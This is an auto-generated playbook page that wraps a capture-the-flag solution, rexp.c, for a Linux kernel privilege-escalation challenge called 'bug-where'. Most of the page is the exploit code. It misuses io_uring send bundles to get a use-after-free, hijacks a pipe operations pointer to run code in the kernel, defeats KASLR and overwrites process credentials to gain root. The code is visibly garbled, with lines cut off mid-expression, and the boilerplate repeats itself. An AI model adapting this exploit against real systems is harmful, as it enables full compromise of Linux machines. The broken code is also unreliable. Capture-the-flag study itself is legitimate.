# rexp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A2940B64542EA265`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/bug-where/solution/rexp.c
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/rexp.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

bug-where LPE - nolibc build for delivery over the challenge's shell.
 * See pwn.c for the full write-up of the bug.

## Concept

bug-where LPE - nolibc build for delivery over the challenge's shell.
 * See pwn.c for the full write-up of the bug.

## Objective

Use the documented rexp script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- rexp
- binary_exploitation

## Phases

### analysis: Review the documented script

bug-where LPE - nolibc build for delivery over the challenge's shell.
 * See pwn.c for the full write-up of the bug.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: rexp

Run the documented rexp script with challenge-specific values.

```c
/* bug-where LPE - nolibc build for delivery over the challenge's shell.
 * See pwn.c for the full write-up of the bug. */
#include 

#ifndef IORING_RECVSEND_BUNDLE
#define IORING_RECVSEND_BUNDLE (1U release call */
#define TASK_CRED 0x7c8			/* commit_creds: mov [r12+0x7c8],rbx */

static long sys3(long n, long a, long b, long c)
{ return __nolibc_syscall3(n, a, b, c); }
static long sys6(long n, long a, long b, long c, long d, long e, long f)
{ return __nolibc_syscall6(n, a, b, c, d, e, f); }

static unsigned *sq_tail, *sq_mask, *sq_array, *cq_head, *cq_tail, *cq_mask;
static struct io_uring_sqe *sqes;
static struct io_uring_cqe *cqes;
static int ring_fd, sfd;
static struct io_uring_buf_ring *br;
static unsigned pub_tail;
static char *bufmem;
static volatile int pwned;
static unsigned long fake_ops[4];

/*
 * Runs in ring 0 as pipe_buf_operations->release(), reached from
 * free_pipe_info() via its retpoline'd ops->release call.  The kernel reaches
 * percpu data as %gs:, so the KASLR slide is
 * needed - and our own return address hands it over: free_pipe_info's
 * indirect call sits at ffffffff8151aa68, so we come back to ...aa6d.
 */
static void __attribute__((noinline)) kpwn(void *p, void *b)
{
	unsigned long ra = (unsigned long) __builtin_return_address(0);
	unsigned long slide, ct, task;
	unsigned int *cred;
	int i;

	(void)p; (void)b;
	slide = (ra & ~0x1fffffUL) - (RA_FREE_PIPE_INFO & ~0x1fffffUL);
	ct = CURRENT_TASK + slide;
	asm volatile ("movq %%gs:(%1), %0" : "=r" (task) : "r" (ct));
	if ((task >> 48) != 0xffff)
		return;
	cred = *(unsigned int **)(task + TASK_CRED);
	if (((unsigned long) cred >> 48) != 0xffff)
		return;
	for (i = 2; i bufs[(pub_tail + i) & mask];
		b->addr = a[i]; b->len = l[i]; b->bid = i;
	}
	pub_tail += n;
	__atomic_store_n(&br->tail, pub_tail, __ATOMIC_RELEASE);
}

static int snd(void)
{
	unsigned tail = *sq_tail, idx = tail & *sq_mask;
	struct io_uring_sqe *s = &sqes[idx];
	unsigned head;

	memset(s, 0, sizeof(*s));
	s->opcode = IORING_OP_SEND; s->fd = sfd; s->len = 0;
	s->flags = IOSQE_BUFFER_SELECT; s->buf_group = BGID;
	s->ioprio = IORING_RECVSEND_BUNDLE; s->msg_flags = MSG_DONTWAIT;
	sq_array[idx] = idx;
	__atomic_store_n(sq_tail, tail + 1, __ATOMIC_RELEASE);

	if (sys6(__NR_io_uring_enter, ring_fd, 1, 1, IORING_ENTER_GETEVENTS, 0, 0)  4, then 4 -> 64, and the buggy
 * tail kfree() drops the new array while kmsg->vec.iovec keeps pointing at it. */
static void arm(unsigned long *addr, unsigned *len)
{
	int i;

	for (i = 0; i  0) { buf[n] = 0; printf("FLAG>>>%s<<<\n", buf); }
		return 0;
	}
	printf("[-] miss (partition)\n");
	return 1;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/bug-where/solution/rexp.c`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/rexp.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
